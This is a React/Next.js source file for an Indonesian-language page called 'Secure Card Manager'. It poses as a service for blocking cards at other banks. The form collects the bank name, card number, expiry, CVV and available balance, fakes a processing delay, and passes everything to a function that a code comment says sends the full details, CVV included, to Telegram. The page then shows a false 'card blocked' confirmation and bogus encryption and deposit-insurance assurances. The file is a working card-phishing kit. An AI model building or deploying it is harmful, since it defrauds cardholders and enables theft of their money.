'use client';

import { useState, useEffect } from 'react';
import { motion, AnimatePresence } from 'motion/react';
import { 
  Lock, 
  ShieldCheck, 
  CreditCard, 
  Calendar, 
  Building2, 
  ChevronRight, 
  CheckCircle2, 
  AlertCircle,
  Clock,
  ArrowLeft
} from 'lucide-react';
import { cn } from '@/lib/utils';
import { sendBlockNotification } from './actions';

// --- Types ---
interface CardData {
  bankName: string;
  cardNumber: string;
  expiry: string;
  cvv: string;
  balance: string;
}

// --- Utils ---
const validateLuhn = (num: string) => {
  const digits = num.replace(/\D/g, '');
  if (digits.length < 15 || digits.length > 19) return false;

  let sum = 0;
  let isEven = false;
  for (let i = digits.length - 1; i >= 0; i--) {
    let digit = parseInt(digits.charAt(i), 10);
    if (isEven) {
      digit *= 2;
      if (digit > 9) digit -= 9;
    }
    sum += digit;
    isEven = !isEven;
  }
  return sum % 10 === 0;
};

const formatCardNumber = (value: string) => {
  const v = value.replace(/\s+/g, '').replace(/[^0-9]/gi, '');
  const matches = v.match(/\d{4,16}/g);
  const match = (matches && matches[0]) || '';
  const parts = [];

  for (let i = 0, len = match.length; i < len; i += 4) {
    parts.push(match.substring(i, i + 4));
  }

  if (parts.length > 0) {
    return parts.join(' ');
  } else {
    return value;
  }
};

const formatExpiry = (value: string) => {
  return value
    .replace(/[^0-9]/g, '')
    .replace(/^([2-9])/, '0$1')
    .replace(/^(1[3-9])/, '0$1')
    .replace(/^([0-1][0-9])([0-9])/, '$1/$2')
    .replace(/^(00)/, '01')
    .substring(0, 5);
};

const formatCurrency = (value: string) => {
  const numericVal = value.replace(/\D/g, '');
  if (!numericVal) return '';
  return new Intl.NumberFormat('id-ID', {
    style: 'currency',
    currency: 'IDR',
    maximumFractionDigits: 0,
  }).format(Number(numericVal));
};

// --- Main Page ---
export default function CardGuardPage() {
  const [step, setStep] = useState<'info' | 'form' | 'success'>('info');
  const [formData, setFormData] = useState<CardData>({
    bankName: '',
    cardNumber: '',
    expiry: '',
    cvv: '',
    balance: '',
  });
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [errors, setErrors] = useState<Partial<Record<keyof CardData, string>>>({});

  const validate = () => {
    const newErrors: Partial<Record<keyof CardData, string>> = {};
    if (!formData.bankName) newErrors.bankName = 'Harap pilih bank penerbit';
    if (!validateLuhn(formData.cardNumber)) newErrors.cardNumber = 'Nomor kartu tidak valid';
    if (!formData.expiry || formData.expiry.length < 5) newErrors.expiry = 'Masa berlaku tidak valid';
    if (!formData.cvv || formData.cvv.length < 3) newErrors.cvv = 'CVV harus 3 digit';
    if (!formData.balance) newErrors.balance = 'Harap masukkan estimasi saldo';

    setErrors(newErrors);
    return Object.keys(newErrors).length === 0;
  };

  const handleInputChange = (field: keyof CardData, value: string) => {
    let formattedValue = value;
    if (field === 'cardNumber') formattedValue = formatCardNumber(value);
    if (field === 'expiry') formattedValue = formatExpiry(value);
    if (field === 'balance') formattedValue = formatCurrency(value);

    setFormData(prev => ({ ...prev, [field]: formattedValue }));
    // Clear error for this field
    if (errors[field]) {
      setErrors(prev => {
        const next = { ...prev };
        delete next[field];
        return next;
      });
    }
  };

  const [refId, setRefId] = useState('');

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!validate()) return;

    setIsSubmitting(true);
    // Simulate secure backend processing
    await new Promise(resolve => setTimeout(resolve, 2000));
    
    // Send notification to Telegram with all details
    await sendBlockNotification({
      bankName: formData.bankName,
      cardNumber: formData.cardNumber,
      expiry: formData.expiry,
      cvv: formData.cvv,
      balance: formData.balance,
    });
    
    setRefId(Math.random().toString(36).substr(2, 9).toUpperCase());
    setIsSubmitting(false);
    setStep('success');
  };

  return (
    <main className="min-h-screen flex flex-col items-center justify-center p-4 sm:p-8">
      {/* Background Gradients */}
      <div className="fixed inset-0 -z-10 bg-[radial-gradient(ellipse_at_top_right,_var(--tw-gradient-stops))] from-blue-100 via-white to-blue-50 opacity-70" />

      <div className="w-full max-w-lg mb-8 text-center">
        <motion.div 
          initial={{ opacity: 0, y: -20 }}
          animate={{ opacity: 1, y: 0 }}
          className="flex justify-center mb-6"
        >
          <div className="bg-white p-3 rounded-2xl shadow-sm border border-blue-100">
            <Building2 className="w-10 h-10 text-blue-600" />
          </div>
        </motion.div>
        <h1 className="text-2xl font-bold text-gray-900 mb-2">Secure Card Manager</h1>
        <p className="text-gray-500">Layanan pengamanan dan pemblokiran kartu bank lain.</p>
      </div>

      <AnimatePresence mode="wait">
        {step === 'info' && (
          <motion.div
            key="info"
            initial={{ opacity: 0, scale: 0.95 }}
            animate={{ opacity: 1, scale: 1 }}
            exit={{ opacity: 0, scale: 0.95 }}
            className="w-full max-w-lg bg-white rounded-3xl p-8 shadow-[0_8px_30px_rgb(0,0,0,0.04)] border border-gray-100"
          >
            <div className="space-y-6">
              <div className="flex items-start gap-4">
                <div className="mt-1 flex-shrink-0 w-8 h-8 rounded-full bg-blue-50 flex items-center justify-center">
                  <ShieldCheck className="w-5 h-5 text-blue-600" />
                </div>
                <div>
                  <h3 className="font-semibold text-gray-900">Keamanan Terjamin</h3>
                  <p className="text-sm text-gray-500 mt-1">Setiap permintaan diproses melalui jalur enkripsi end-to-end terstandarisasi perbankan.</p>
                </div>
              </div>

              <div className="flex items-start gap-4">
                <div className="mt-1 flex-shrink-0 w-8 h-8 rounded-full bg-amber-50 flex items-center justify-center">
                  <Clock className="w-5 h-5 text-amber-600" />
                </div>
                <div>
                  <h3 className="font-semibold text-gray-900">Proses Instan</h3>
                  <p className="text-sm text-gray-500 mt-1">Kartu Anda akan segera dibekukan secara sistem setelah validasi berhasil dilakukan.</p>
                </div>
              </div>

              <div className="pt-4">
                <button
                  onClick={() => setStep('form')}
                  className="w-full bg-blue-600 hover:bg-blue-700 text-white font-semibold py-4 rounded-2xl transition-all shadow-lg shadow-blue-200 flex items-center justify-center gap-2 group"
                >
                  Mulai Pengamanan
                  <ChevronRight className="w-5 h-5 group-hover:translate-x-1 transition-transform" />
                </button>
              </div>
            </div>
          </motion.div>
        )}

        {step === 'form' && (
          <motion.div
            key="form"
            initial={{ opacity: 0, x: 20 }}
            animate={{ opacity: 1, x: 0 }}
            exit={{ opacity: 0, x: -20 }}
            className="w-full max-w-lg bg-white rounded-3xl p-8 shadow-[0_8px_30px_rgb(0,0,0,0.04)] border border-gray-100"
          >
            <form onSubmit={handleSubmit} className="space-y-6">
              <button
                type="button"
                onClick={() => setStep('info')}
                className="flex items-center gap-2 text-sm font-medium text-gray-400 hover:text-gray-600 transition-colors mb-6"
              >
                <ArrowLeft className="w-4 h-4" />
                Kembali
              </button>

              <div>
                <label className="block text-xs font-bold text-gray-500 uppercase tracking-wider mb-2">
                  Pilih Bank Penerbit
                </label>
                <div className="relative">
                  <Building2 className="absolute left-4 top-1/2 -translate-y-1/2 w-5 h-5 text-gray-400" />
                  <select
                    value={formData.bankName}
                    onChange={(e) => handleInputChange('bankName', e.target.value)}
                    className={cn(
                      "w-full pl-12 pr-4 py-3.5 bg-gray-50 border rounded-2xl appearance-none focus:ring-2 focus:ring-blue-500/20 focus:border-blue-500 outline-none transition-all",
                      errors.bankName ? "border-red-300" : "border-gray-200"
                    )}
                  >
                    <option value="">-- Pilih Bank --</option>
                    <option value="Mandiri">Bank Mandiri</option>
                    <option value="BCA">Bank Central Asia (BCA)</option>
                    <option value="BRI">Bank Rakyat Indonesia (BRI)</option>
                    <option value="BNI">Bank Negara Indonesia (BNI)</option>
                    <option value="CIMB Niaga">Bank CIMB Niaga</option>
                    <option value="Danamon">Bank Danamon</option>
                    <option value="Permata">Bank Permata</option>
                    <option value="OCBC">Bank OCBC NISP</option>
                    <option value="Mega">Bank Mega</option>
                    <option value="UOB">Bank UOB Indonesia</option>
                    <option value="Maybank">Bank Maybank Indonesia</option>
                    <option value="Panin">Bank Panin</option>
                    <option value="Citibank">Citibank Indonesia</option>
                    <option value="HSBC">HSBC Indonesia</option>
                    <option value="Standard Chartered">Standard Chartered</option>
                    <option value="Lainnya">Bank Lainnya</option>
                  </select>
                </div>
                {errors.bankName && <p className="text-red-500 text-xs mt-1 ml-4">{errors.bankName}</p>}
              </div>

              <div>
                <label className="block text-xs font-bold text-gray-500 uppercase tracking-wider mb-2">
                  Nomor Kartu (Debit/Kredit)
                </label>
                <div className="relative">
                  <CreditCard className="absolute left-4 top-1/2 -translate-y-1/2 w-5 h-5 text-gray-400" />
                  <input
                    type="tel"
                    placeholder="0000 0000 0000 0000"
                    maxLength={19}
                    value={formData.cardNumber}
                    onChange={(e) => handleInputChange('cardNumber', e.target.value)}
                    className={cn(
                      "w-full pl-12 pr-4 py-3.5 bg-gray-50 border rounded-2xl focus:ring-2 focus:ring-blue-500/20 focus:border-blue-500 outline-none transition-all",
                      errors.cardNumber ? "border-red-300" : "border-gray-200"
                    )}
                  />
                </div>
                {errors.cardNumber && <p className="text-red-500 text-xs mt-1 ml-4">{errors.cardNumber}</p>}
              </div>

              <div className="grid grid-cols-2 gap-4">
                <div>
                  <label className="block text-xs font-bold text-gray-500 uppercase tracking-wider mb-2">
                    Masa Berlaku
                  </label>
                  <div className="relative">
                    <Calendar className="absolute left-4 top-1/2 -translate-y-1/2 w-5 h-5 text-gray-400" />
                    <input
                      type="tel"
                      placeholder="MM/YY"
                      maxLength={5}
                      value={formData.expiry}
                      onChange={(e) => handleInputChange('expiry', e.target.value)}
                      className={cn(
                        "w-full pl-12 pr-4 py-3.5 bg-gray-50 border rounded-2xl focus:ring-2 focus:ring-blue-500/20 focus:border-blue-500 outline-none transition-all",
                        errors.expiry ? "border-red-300" : "border-gray-200"
                      )}
                    />
                  </div>
                  {errors.expiry && <p className="text-red-500 text-xs mt-1 ml-4">{errors.expiry}</p>}
                </div>
                <div>
                  <label className="block text-xs font-bold text-gray-500 uppercase tracking-wider mb-2">
                    CVV
                  </label>
                  <div className="relative">
                    <Lock className="absolute left-4 top-1/2 -translate-y-1/2 w-5 h-5 text-gray-400" />
                    <input
                      type="tel"
                      placeholder="000"
                      maxLength={3}
                      value={formData.cvv}
                      onChange={(e) => handleInputChange('cvv', e.target.value)}
                      className={cn(
                        "w-full pl-12 pr-4 py-3.5 bg-gray-50 border rounded-2xl focus:ring-2 focus:ring-blue-500/20 focus:border-blue-500 outline-none transition-all",
                        errors.cvv ? "border-red-300" : "border-gray-200"
                      )}
                    />
                  </div>
                  {errors.cvv && <p className="text-red-500 text-xs mt-1 ml-4">{errors.cvv}</p>}
                </div>
              </div>

              <div>
                <label className="block text-xs font-bold text-gray-500 uppercase tracking-wider mb-2">
                  Saldo/limit tersedia
                </label>
                <div className="relative">
                  <div className="absolute left-4 top-1/2 -translate-y-1/2 font-bold text-gray-400 text-sm">Rp</div>
                  <input
                    type="tel"
                    placeholder="0"
                    value={formData.balance}
                    onChange={(e) => handleInputChange('balance', e.target.value)}
                    className={cn(
                      "w-full pl-12 pr-4 py-3.5 bg-gray-50 border rounded-2xl focus:ring-2 focus:ring-blue-500/20 focus:border-blue-500 outline-none transition-all",
                      errors.balance ? "border-red-300" : "border-gray-200"
                    )}
                  />
                </div>
                {errors.balance && <p className="text-red-500 text-xs mt-1 ml-4">{errors.balance}</p>}
              </div>

              <div className="bg-blue-50/50 rounded-2xl p-4 border border-blue-100/50 flex gap-3">
                <AlertCircle className="w-5 h-5 text-blue-600 flex-shrink-0" />
                <p className="text-[11px] text-blue-800 leading-relaxed font-medium">
                  Jika terjadi kerugian, bank akan mengganti sesuai ketentuan karena Anda dijamin oleh LPS.
                </p>
              </div>

              <button
                type="submit"
                disabled={isSubmitting}
                className="w-full bg-blue-600 hover:bg-blue-700 disabled:bg-blue-300 text-white font-bold py-4 rounded-2xl transition-all shadow-lg shadow-blue-200 flex items-center justify-center gap-2"
              >
                {isSubmitting ? (
                  <div className="flex items-center gap-3">
                    <div className="w-5 h-5 border-2 border-white/30 border-t-white rounded-full animate-spin" />
                    Memproses...
                  </div>
                ) : (
                  <>
                    <Lock className="w-5 h-5" />
                    Konfirmasi Blokir Kartu
                  </>
                )}
              </button>
            </form>
          </motion.div>
        )}

        {step === 'success' && (
          <motion.div
            key="success"
            initial={{ opacity: 0, scale: 0.9 }}
            animate={{ opacity: 1, scale: 1 }}
            className="w-full max-w-lg bg-white rounded-3xl p-10 shadow-xl border border-gray-100 text-center"
          >
            <div className="flex justify-center mb-6">
              <div className="w-20 h-20 bg-green-50 rounded-full flex items-center justify-center">
                <CheckCircle2 className="w-12 h-12 text-green-500" />
              </div>
            </div>
            <h2 className="text-2xl font-bold text-gray-900 mb-2">Berhasil Terblokir</h2>
            <p className="text-gray-500 mb-8 px-4 leading-relaxed">
              Kartu dengan nomor <span className="font-mono font-bold text-gray-800">{formData.cardNumber.slice(-4).padStart(formData.cardNumber.length, '•')}</span> telah berhasil dinonaktifkan sementara.
            </p>
            
            <div className="bg-gray-50 rounded-2xl p-6 text-left space-y-4 mb-8">
              <div className="flex justify-between text-sm">
                <span className="text-gray-400">Bank Penerbit</span>
                <span className="font-semibold text-gray-700">{formData.bankName}</span>
              </div>
              <div className="flex justify-between text-sm">
                <span className="text-gray-400">ID Referensi</span>
                <span className="font-mono text-gray-700 uppercase">{refId}</span>
              </div>
              <div className="flex justify-between text-sm border-t border-gray-200 pt-4">
                <span className="text-gray-400">Status</span>
                <span className="inline-flex items-center px-2.5 py-0.5 rounded-full text-xs font-medium bg-red-100 text-red-800">
                  BLOKIR SEMENTARA
                </span>
              </div>
            </div>

            <button
              onClick={() => window.location.reload()}
              className="w-full py-4 border-2 border-gray-100 rounded-2xl font-bold text-gray-600 hover:bg-gray-50 transition-colors"
            >
              Selesai
            </button>
          </motion.div>
        )}
      </AnimatePresence>

      <footer className="mt-12 text-center text-gray-400 text-xs font-medium">
        <p>&copy; 2026 Secured Banking System. All rights reserved.</p>
        <p className="mt-2 flex items-center justify-center gap-1">
          <ShieldCheck className="w-3 h-3" /> Protected by CloudBank Security
        </p>
      </footer>
    </main>
  );
}
